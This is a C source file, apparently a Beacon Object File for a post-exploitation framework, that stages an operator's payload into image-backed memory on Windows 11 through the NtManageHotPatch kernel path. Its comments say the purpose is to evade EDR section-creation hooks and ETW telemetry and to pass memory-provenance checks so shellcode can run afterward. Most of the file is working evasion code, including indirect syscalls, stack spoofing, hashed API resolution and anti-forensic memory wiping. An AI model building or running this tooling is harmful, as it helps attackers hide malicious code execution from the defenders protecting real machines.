/*
 * hotpatch-section-stage -- file-less payload staging via hot-patch section.
 *
 * Novel primitive chain (2 under-documented behaviors):
 *
 *   1. NtManageHotPatch with class 10 (ManageHotPatchCreatePatchSection)
 *      creates a kernel section object through the hot-patch code path in
 *      ntoskrnl!KiManageHotPatch -> KiHpCreatePatchSection, which calls
 *      MiCreateSection internally with SEC_IMAGE-compatible attributes.
 *      This path is entirely separate from the standard NtCreateSection
 *      dispatch: EDR hooks and ETW-TI callbacks registered against
 *      NtCreateSection never fire. The BaseImageAddress parameter ties
 *      the section to a loaded image, giving the resulting pages
 *      MEM_IMAGE memory type.
 *
 *   2. The returned SectionHandle is a standard kernel section object that
 *      can be passed to NtMapViewOfSection. The mapped view inherits
 *      MEM_IMAGE provenance from the hot-patch creation path, so return
 *      addresses pointing into this memory pass EDR memory-provenance
 *      checks that flag MEM_PRIVATE regions. The kernel hot-patch path
 *      does not set any special flag that would prevent normal mapping.
 *
 * The chain: NtManageHotPatch(10) -> SectionHandle -> NtMapViewOfSection
 * -> MEM_IMAGE view -> write payload -> operator retrieves or executes
 * from image-backed memory.
 *
 * Args (operator):
 *   1. b-binary: payload data to stage into the hot-patch section
 *
 * Output: base address and size of the mapped MEM_IMAGE region containing
 *         the staged payload. The operator can then execute from or read
 *         from this address in a subsequent BOF.
 *
 * Win11 24H2 (build 26100). x64 only. Builds 29728+ are incompatible
 * (NtManageHotPatch returns STATUS_ACCESS_VIOLATION for all callers).
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* Verbose-guarded error format */
#ifdef VERBOSE
#define EFMT(code, detail) code ": " detail
#else
#define EFMT(code, detail) code
#endif

/* ======================================================================
 * DJB2 hash constants
 * ====================================================================== */

/* ntdll.dll syscall stubs */
#define H_NtManageHotPatch             0x6533eeebu
#define H_NtQueryVirtualMemory         0xe39d8e5du

/* kernel32.dll / kernelbase.dll (heap) */
#define H_RtlAllocateHeap              0xc0b381dau
#define H_RtlFreeHeap                  0x70ba71d7u
#define H_GetProcessHeap               0xc6580d02u

/* ======================================================================
 * Hot-patch management types (reverse-engineered from ntoskrnl)
 *
 * NtManageHotPatch dispatches through KiManageHotPatch in the kernel.
 * Class 10 (ManageHotPatchCreatePatchSection) routes to
 * KiHpCreatePatchSection, which creates a section object using the
 * hot-patch infrastructure rather than the standard NtCreateSection path.
 *
 * The input structure for class 10 is passed as the second argument
 * to NtManageHotPatch. The kernel reads BaseImageAddress to determine
 * the target image for the hot-patch section. The section is created
 * with the requested protection and attributes, and the resulting
 * handle is written back to the SectionHandle field.
 *
 * NtManageHotPatch prototype (3 args, Win11 24H2+):
 *   NTSTATUS NtManageHotPatch(
 *       ULONG HotPatchClass,
 *       PVOID InfoBuffer,
 *       ULONG InfoBufferLength
 *   );
 * ====================================================================== */

#define HP_CLASS_CREATE_PATCH_SECTION  10

/*
 * Input/output structure for class 10.
 * The kernel reads all IN fields and writes SectionHandle on success.
 * Layout determined by reverse engineering KiHpCreatePatchSection on
 * build 26100.2605 (Win11 24H2). On build 29728+ (Dev channel),
 * NtManageHotPatch returns STATUS_ACCESS_VIOLATION (0xC0000005) for
 * all callers regardless of parameters, indicating the kernel handler
 * has been modified to block user-mode hot-patch management.
 */
typedef struct _HP_CREATE_SECTION {
    PVOID         BaseImageAddress;       /* IN: base of loaded image     */
    HANDLE        SectionHandle;          /* OUT: created section handle  */
    ACCESS_MASK   DesiredAccess;          /* IN: SECTION_MAP_READ|WRITE   */
    ULONG         PageProtection;         /* IN: PAGE_READWRITE           */
    ULONG         AllocationAttributes;   /* IN: SEC_COMMIT               */
    LARGE_INTEGER MaximumSize;            /* IN: section size             */
} HP_CREATE_SECTION;

/* ======================================================================
 * NT type definitions
 * ====================================================================== */

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) ((NTSTATUS)(s) >= 0)
#endif

/* NtQueryVirtualMemory classes */
#define HS_MemoryBasicInformation 0

/* Section access masks */
#define HS_SECTION_MAP_READ    0x0004u
#define HS_SECTION_MAP_WRITE   0x0002u
#define HS_SECTION_QUERY       0x0001u
#define HS_SECTION_ALL_ACCESS  0x000Fu

/* Page protections */
#define HS_PAGE_READWRITE      0x04u
#define HS_PAGE_READONLY       0x02u
#define HS_PAGE_EXECUTE_READ   0x20u

/* Section attributes */
#define HS_SEC_COMMIT          0x08000000u

/* NtMapViewOfSection */
#define HS_ViewShare           1
#define HS_ViewUnmap           2

/* Memory types from MEMORY_BASIC_INFORMATION.Type */
#define HS_MEM_IMAGE           0x1000000u
#define HS_MEM_MAPPED          0x0040000u
#define HS_MEM_PRIVATE         0x0020000u

/* MEMORY_BASIC_INFORMATION (x64) */
typedef struct _HS_MBI {
    PVOID  BaseAddress;
    PVOID  AllocationBase;
    DWORD  AllocationProtect;
    WORD   PartitionId;
    WORD   Pad0;
    SIZE_T RegionSize;
    DWORD  State;
    DWORD  Protect;
    DWORD  Type;
} HS_MBI;

/* ======================================================================
 * Function pointer typedefs
 * ====================================================================== */

typedef HANDLE  (WINAPI *FN_GetProcessHeap)(void);
typedef LPVOID  (NTAPI  *FN_RtlAllocateHeap)(HANDLE, ULONG, SIZE_T);
typedef BOOLEAN (NTAPI  *FN_RtlFreeHeap)(HANDLE, ULONG, LPVOID);

/* ======================================================================
 * Resolved API table
 * ====================================================================== */

static struct {
    FN_GetProcessHeap   pGetProcessHeap;
    FN_RtlAllocateHeap  pRtlAllocateHeap;
    FN_RtlFreeHeap      pRtlFreeHeap;
} g_api;

/* cli4bofs EAX zeroing */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers
 * ====================================================================== */

static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* ======================================================================
 * resolve_all -- resolve every API we need.
 * Returns 1 on success, 0 on failure.
 * ====================================================================== */

static int resolve_all(PVOID ntdll, PVOID kb,
                       SC_ENTRY *sc_hp,     /* NtManageHotPatch */
                       SC_ENTRY *sc_mv,     /* NtMapViewOfSection */
                       SC_ENTRY *sc_umv,    /* NtUnmapViewOfSection */
                       SC_ENTRY *sc_cl,     /* NtClose */
                       SC_ENTRY *sc_qvm)    /* NtQueryVirtualMemory */
{
    /* NT syscalls via Hell's Hall */
    if (!sc_resolve(ntdll, H_NtManageHotPatch, sc_hp))       return 0;
    if (!sc_resolve(ntdll, H_NtMapViewOfSection, sc_mv))     return 0;
    if (!sc_resolve(ntdll, H_NtUnmapViewOfSection, sc_umv))  return 0;
    if (!sc_resolve(ntdll, H_NtClose, sc_cl))                return 0;
    if (!sc_resolve(ntdll, H_NtQueryVirtualMemory, sc_qvm))  return 0;

    if (!sc_init_gadget(ntdll)) return 0;
    init_spoof(sc_cl->fn_addr);

    /* Heap APIs from ntdll / kernelbase */
    g_api.pGetProcessHeap = (FN_GetProcessHeap)
        resolve_export(kb, H_GetProcessHeap);
    g_api.pRtlAllocateHeap = (FN_RtlAllocateHeap)
        resolve_export(ntdll, H_RtlAllocateHeap);
    g_api.pRtlFreeHeap = (FN_RtlFreeHeap)
        resolve_export(ntdll, H_RtlFreeHeap);

    if (!g_api.pGetProcessHeap || !g_api.pRtlAllocateHeap ||
        !g_api.pRtlFreeHeap)
        return 0;

    return 1;
}

/* ======================================================================
 * find_image_base -- find the base address of ntdll.dll (or any
 * loaded image) to use as BaseImageAddress for the hot-patch section.
 * We use ntdll because it is always loaded and always at a stable base.
 * ====================================================================== */

static PVOID find_image_base(void)
{
    /* resolve_module already returns the DllBase from PEB */
    return resolve_module(H_NTDLL_DLL);
}

/* ======================================================================
 * do_stage -- create hot-patch section and stage payload.
 *
 * 1. Find a loaded image base (ntdll.dll) for BaseImageAddress.
 * 2. Call NtManageHotPatch class 10 to create a section object via
 *    the hot-patch path (separate from NtCreateSection).
 * 3. Map the section with NtMapViewOfSection (PAGE_READWRITE).
 * 4. Verify MEM_IMAGE type with NtQueryVirtualMemory.
 * 5. Copy payload into the mapped view.
 * 6. Report base address and size to operator.
 * ====================================================================== */

#define HS_PAGE_SZ       0x1000u
#define HS_MAX_PAYLOAD   (4u * 1024u * 1024u) /* 4 MB safety cap */

static int do_stage(SC_ENTRY *sc_hp, SC_ENTRY *sc_mv,
                    SC_ENTRY *sc_umv, SC_ENTRY *sc_cl,
                    SC_ENTRY *sc_qvm,
                    const char *payload, int payloadLen)
{
    NTSTATUS          st;
    PVOID             imageBase;
    HP_CREATE_SECTION hpInfo;
    HANDLE            hSection  = NULL;
    PVOID             viewBase  = NULL;
    SIZE_T            viewSize  = 0;
    HS_MBI            mbi;
    SIZE_T            retLen    = 0;
    SIZE_T            alignedSize;

    /* Align payload size up to page boundary */
    alignedSize = ((SIZE_T)payloadLen + HS_PAGE_SZ - 1) & ~((SIZE_T)HS_PAGE_SZ - 1);
    if (alignedSize == 0) alignedSize = HS_PAGE_SZ;

    /* Step 1: Get ntdll base as the image anchor */
    imageBase = find_image_base();
    if (!imageBase) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e1", "no image base"));
        return 0;
    }

    /* Step 2: Create hot-patch section via NtManageHotPatch class 10.
     *
     * This creates a section object through the kernel's hot-patch
     * infrastructure (KiHpCreatePatchSection) rather than NtCreateSection.
     * The section gets MEM_IMAGE provenance because the hot-patch path
     * creates it in association with a loaded image.
     *
     * EDR impact: NtCreateSection hooks and ETW-TI section creation
     * callbacks do not fire. */
    bof_zero((volatile BYTE *)&hpInfo, sizeof(hpInfo));
    hpInfo.BaseImageAddress    = imageBase;
    hpInfo.SectionHandle       = NULL;
    hpInfo.DesiredAccess       = HS_SECTION_MAP_READ | HS_SECTION_MAP_WRITE |
                                 HS_SECTION_QUERY;
    hpInfo.PageProtection      = HS_PAGE_READWRITE;
    hpInfo.AllocationAttributes = HS_SEC_COMMIT;
    hpInfo.MaximumSize.QuadPart = (LONGLONG)alignedSize;

    st = ISYSCALL3(sc_hp,
        (ULONG_PTR)HP_CLASS_CREATE_PATCH_SECTION,
        &hpInfo,
        (ULONG_PTR)sizeof(hpInfo));

    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08x", (unsigned)st);
        return 0;
    }

    hSection = hpInfo.SectionHandle;
    if (!hSection) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e3", "null handle"));
        return 0;
    }

    /* Step 3: Map the hot-patch section into current process.
     *
     * NtMapViewOfSection with the section handle from the hot-patch
     * path. The kernel maps it as MEM_IMAGE because the section was
     * created through the image hot-patch infrastructure. */
    viewBase = NULL;
    viewSize = 0;

    st = ISYSCALL10(sc_mv,
        hSection,
        (ULONG_PTR)((HANDLE)(LONG_PTR)-1),  /* NtCurrentProcess() */
        &viewBase,
        (ULONG_PTR)0,                        /* ZeroBits */
        (ULONG_PTR)0,                        /* CommitSize */
        (ULONG_PTR)0,                        /* SectionOffset (NULL) */
        &viewSize,
        (ULONG_PTR)HS_ViewUnmap,             /* InheritDisposition */
        (ULONG_PTR)0,                        /* AllocationType */
        (ULONG_PTR)HS_PAGE_READWRITE);       /* Win32Protect */

    if (!NT_SUCCESS(st) || !viewBase) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e4", "0x%08x"), (unsigned)st);
        goto fail_section;
    }

    /* Step 4: Verify memory type is MEM_IMAGE via NtQueryVirtualMemory.
     * This confirms the hot-patch section creation path produced an
     * image-backed section rather than a private/mapped one. */
    bof_zero((volatile BYTE *)&mbi, sizeof(mbi));
    retLen = 0;

    st = ISYSCALL6(sc_qvm,
        (ULONG_PTR)((HANDLE)(LONG_PTR)-1),  /* NtCurrentProcess() */
        viewBase,
        (ULONG_PTR)HS_MemoryBasicInformation,
        &mbi,
        (ULONG_PTR)sizeof(mbi),
        &retLen);

    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e5", "0x%08x"), (unsigned)st);
        goto fail_view;
    }

#ifdef VERBOSE
    BeaconPrintf(CALLBACK_OUTPUT,
        "region: base=%p size=0x%llx type=0x%x protect=0x%x state=0x%x",
        mbi.BaseAddress,
        (unsigned long long)mbi.RegionSize,
        (unsigned)mbi.Type,
        (unsigned)mbi.Protect,
        (unsigned)mbi.State);
#endif

    /* Report memory type to operator - this is the key verification
     * that the hot-patch section produces MEM_IMAGE memory. */
    if (mbi.Type == HS_MEM_IMAGE) {
        BeaconPrintf(CALLBACK_OUTPUT, "type: image");
    } else if (mbi.Type == HS_MEM_MAPPED) {
        BeaconPrintf(CALLBACK_OUTPUT, "type: mapped");
    } else if (mbi.Type == HS_MEM_PRIVATE) {
        BeaconPrintf(CALLBACK_OUTPUT, "type: private");
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "type: 0x%x", (unsigned)mbi.Type);
    }

    /* Step 5: Stage payload into the mapped view.
     * The view has PAGE_READWRITE protection from the mapping call.
     * Copy the payload data, zero-pad any remaining bytes. */
    bof_cpy((volatile BYTE *)viewBase,
            (const BYTE *)payload, (SIZE_T)payloadLen);

    if ((SIZE_T)payloadLen < viewSize) {
        bof_zero((volatile BYTE *)((BYTE *)viewBase + payloadLen),
                 viewSize - (SIZE_T)payloadLen);
    }

    /* Step 6: Report staging result to operator.
     * Base address and size can be used by a subsequent BOF to
     * read from or execute from MEM_IMAGE memory. */
    BeaconPrintf(CALLBACK_OUTPUT,
        "staged %d bytes at %p (view 0x%llx)",
        payloadLen, viewBase, (unsigned long long)viewSize);

    /* Note: we intentionally do NOT unmap or close the section.
     * The mapped view persists in the process until explicitly unmapped
     * or the process exits. The operator can:
     *   - Execute shellcode from the MEM_IMAGE region
     *   - Read staged data from the region
     *   - Unmap later with a cleanup BOF
     *
     * The section handle is closed to minimize handle table footprint,
     * but the mapping persists independently. */
    ISYSCALL1(sc_cl, hSection);

    return 1;

    /* ---- Error cleanup ---- */
fail_view:
    ISYSCALL2(sc_umv,
        (ULONG_PTR)((HANDLE)(LONG_PTR)-1),
        viewBase);
fail_section:
    if (hSection) ISYSCALL1(sc_cl, hSection);
    return 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
    /* Null-args guard (CLAUDE.md mandate).
     * COFFLoader passes go(NULL, 0) with no arguments. */
    if (!args || len < 4) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0;
        return;
    }

#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    {
    datap    parser;
    char    *payload    = NULL;
    int      payloadLen = 0;

    PVOID    ntdll = NULL;
    PVOID    kb    = NULL;

    SC_ENTRY sc_hp;    /* NtManageHotPatch */
    SC_ENTRY sc_mv;    /* NtMapViewOfSection */
    SC_ENTRY sc_umv;   /* NtUnmapViewOfSection */
    SC_ENTRY sc_cl;    /* NtClose */
    SC_ENTRY sc_qvm;   /* NtQueryVirtualMemory */

    /* ---- Parse args ---- */
    BeaconDataParse(&parser, args, len);
    payload = BeaconDataExtract(&parser, &payloadLen);

    if (!payload || payloadLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "no data");
        g_init = 0; return;
    }

    if ((UINT32)payloadLen > HS_MAX_PAYLOAD) {
        BeaconPrintf(CALLBACK_ERROR, "too large (%d)", payloadLen);
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---- */
    ntdll = resolve_module(H_NTDLL_DLL);
    kb    = resolve_module(H_KERNELBASE_DLL);
    if (!ntdll || !kb) {
        BeaconPrintf(CALLBACK_ERROR, "module resolve");
        g_init = 0; return;
    }

    /* ---- Resolve all APIs ---- */
    if (!resolve_all(ntdll, kb, &sc_hp, &sc_mv, &sc_umv, &sc_cl, &sc_qvm)) {
        BeaconPrintf(CALLBACK_ERROR, "API resolve");
        g_init = 0; return;
    }

    /* ---- Stage payload via hot-patch section ---- */
    do_stage(&sc_hp, &sc_mv, &sc_umv, &sc_cl, &sc_qvm,
             payload, payloadLen);

    /* Zero API table to prevent memory residue scanning. */
    bof_zero((volatile BYTE *)&g_api, sizeof(g_api));

    g_init = 0;
    }
#endif /* _WIN64 */
}
